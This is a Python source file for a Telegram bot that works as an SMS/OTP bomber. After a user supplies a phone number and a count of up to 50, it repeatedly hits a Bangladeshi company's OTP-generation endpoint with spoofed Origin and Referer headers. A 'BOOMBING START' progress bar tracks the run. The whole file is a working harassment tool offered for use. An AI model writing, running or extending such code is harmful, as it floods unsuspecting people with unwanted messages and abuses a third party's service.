# language: Python 3.11, file: main.py, target: Railway worker (Telegram long polling)
import os
import threading
import time

import requests

BOT_TOKEN = os.environ.get("BOT_TOKEN", "").strip()
TG = f"https://api.telegram.org/bot{BOT_TOKEN}"

HOST = "https://app-support.brilliant.com.bd"
SEND_URL = HOST + "/api/v1/users/generate-otp"

HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json",
    "X-Requested-With": "XMLHttpRequest",
    "Origin": HOST,
    "Referer": HOST + "/",
}

FOOTER = "BOT OWNER - SHAKIB2016.T.ME ✅"
PROMPT = "🔑 Brilliant নম্বর দিন\n(১১ ডিজিট, যেমন 09638XXXXXXX, 017XXXXXXXX)"

SESSIONS = {}
LOCK = threading.Lock()


def tg(method, **params):
    try:
        r = requests.post(f"{TG}/{method}", json=params, timeout=60)
        return r.json()
    except Exception as e:
        return {"ok": False, "error": str(e)}


def send_msg(chat_id, text, reply_markup=None):
    p = {"chat_id": chat_id, "text": text}
    if reply_markup:
        p["reply_markup"] = reply_markup
    r = tg("sendMessage", **p)
    return r["result"]["message_id"] if r.get("ok") else None


def edit_msg(chat_id, message_id, text, reply_markup=None):
    p = {"chat_id": chat_id, "message_id": message_id, "text": text}
    if reply_markup:
        p["reply_markup"] = reply_markup
    return tg("editMessageText", **p)


def answer_cb(cb_id):
    return tg("answerCallbackQuery", callback_query_id=cb_id)


def session(chat_id):
    with LOCK:
        return SESSIONS.setdefault(chat_id, {"state": "phone", "phone": None, "amount_msg_id": None})


def amount_keyboard():
    return {"inline_keyboard": [
        [{"text": "1", "callback_data": "amt:1"},
         {"text": "5", "callback_data": "amt:5"},
         {"text": "10", "callback_data": "amt:10"}],
        [{"text": "25", "callback_data": "amt:25"},
         {"text": "50", "callback_data": "amt:50"}],
    ]}


def post_otp(phone):
    try:
        r = requests.post(SEND_URL, json={"brilliant_number": phone}, headers=HEADERS, timeout=30)
        return r.status_code
    except Exception:
        return 0


def progress_text(done, n):
    filled = round(done / n * 10)
    bar = "█" * filled + "░" * (10 - filled)
    pct = round(done / n * 100)
    return f"🔥 BOOMBING START 🔥\n\n⏳ {done}/{n}  {bar}  {pct}%\n\n{FOOTER}"


def run_loop(chat_id, phone, n, mid):
    if mid:
        edit_msg(chat_id, mid, progress_text(0, n))
    else:
        mid = send_msg(chat_id, progress_text(0, n))

    for i in range(1, n + 1):
        status = post_otp(phone)
        if status == 429:
            if mid:
                edit_msg(chat_id, mid, progress_text(i, n))
            break
        if i % 5 == 0 or i == n:
            if mid:
                edit_msg(chat_id, mid, progress_text(i, n))
        if i < n:
            time.sleep(0.3)


def start_loop(chat_id, phone, n, mid):
    with LOCK:
        s = SESSIONS.get(chat_id)
        if s and s.get("state") == "running":
            return False
        if s:
            s["state"] = "running"
    threading.Thread(target=_loop_wrapper, args=(chat_id, phone, n, mid), daemon=True).start()
    return True


def _loop_wrapper(chat_id, phone, n, mid):
    try:
        run_loop(chat_id, phone, n, mid)
    finally:
        with LOCK:
            s = SESSIONS.get(chat_id)
            if s:
                s["state"] = "phone"
                s["phone"] = None
                s["amount_msg_id"] = None


def handle_message(msg):
    chat_id = msg["chat"]["id"]
    text = (msg.get("text") or "").strip()
    s = session(chat_id)

    if text == "/start" or text.startswith("/start"):
        with LOCK:
            s["state"] = "phone"
            s["phone"] = None
            s["amount_msg_id"] = None
        send_msg(chat_id, f"{PROMPT}\n\n{FOOTER}")
        return

    if text.startswith("/"):
        return

    state = s.get("state", "phone")

    if state == "phone":
        digits = "".join(ch for ch in text if ch.isdigit())
        if len(digits) != 11:
            send_msg(chat_id, f"{PROMPT}\n\n{FOOTER}")
            return
        with LOCK:
            s["phone"] = digits
            s["state"] = "amount"
        mid = send_msg(
            chat_id,
            f"নম্বর: {digits}\nAMOUNT\n\n{FOOTER}",
            reply_markup=amount_keyboard(),
        )
        with LOCK:
            s["amount_msg_id"] = mid
        return

    if state == "amount":
        if not text.isdigit():
            send_msg(chat_id, f"AMOUNT — বাটন চাপুন\n\n{FOOTER}", reply_markup=amount_keyboard())
            return
        n = int(text)
        if n < 1 or n > 50:
            send_msg(chat_id, f"AMOUNT — 1 থেকে 50\n\n{FOOTER}", reply_markup=amount_keyboard())
            return
        phone = s.get("phone")
        mid = s.get("amount_msg_id")
        if not phone:
            return
        if start_loop(chat_id, phone, n, mid):
            if not mid:
                send_msg(chat_id, progress_text(0, n))
        return


def handle_callback(cb):
    cb_id = cb["id"]
    chat_id = cb["message"]["chat"]["id"]
    mid = cb["message"]["message_id"]
    data = cb.get("data", "")
    s = session(chat_id)

    if data.startswith("amt:"):
        if not s.get("phone") or s.get("state") != "amount":
            answer_cb(cb_id)
            return
        n = int(data.split(":", 1)[1])
        if n < 1 or n > 50:
            answer_cb(cb_id)
            return
        answer_cb(cb_id)
        phone = s["phone"]
        start_loop(chat_id, phone, n, mid)
        return

    answer_cb(cb_id)


def handle_update(upd):
    if "message" in upd:
        handle_message(upd["message"])
    elif "callback_query" in upd:
        handle_callback(upd["callback_query"])


def main():
    if not BOT_TOKEN:
        raise SystemExit("BOT_TOKEN env var missing")
    offset = 0
    print("bot started", flush=True)
    while True:
        try:
            r = requests.get(f"{TG}/getUpdates", params={"offset": offset, "timeout": 30}, timeout=60)
            updates = r.json().get("result", [])
        except Exception as e:
            print("poll error:", e, flush=True)
            time.sleep(2)
            continue
        for upd in updates:
            offset = upd["update_id"] + 1
            try:
                handle_update(upd)
            except Exception as e:
                print("handle error:", e, flush=True)


if __name__ == "__main__":
    main()
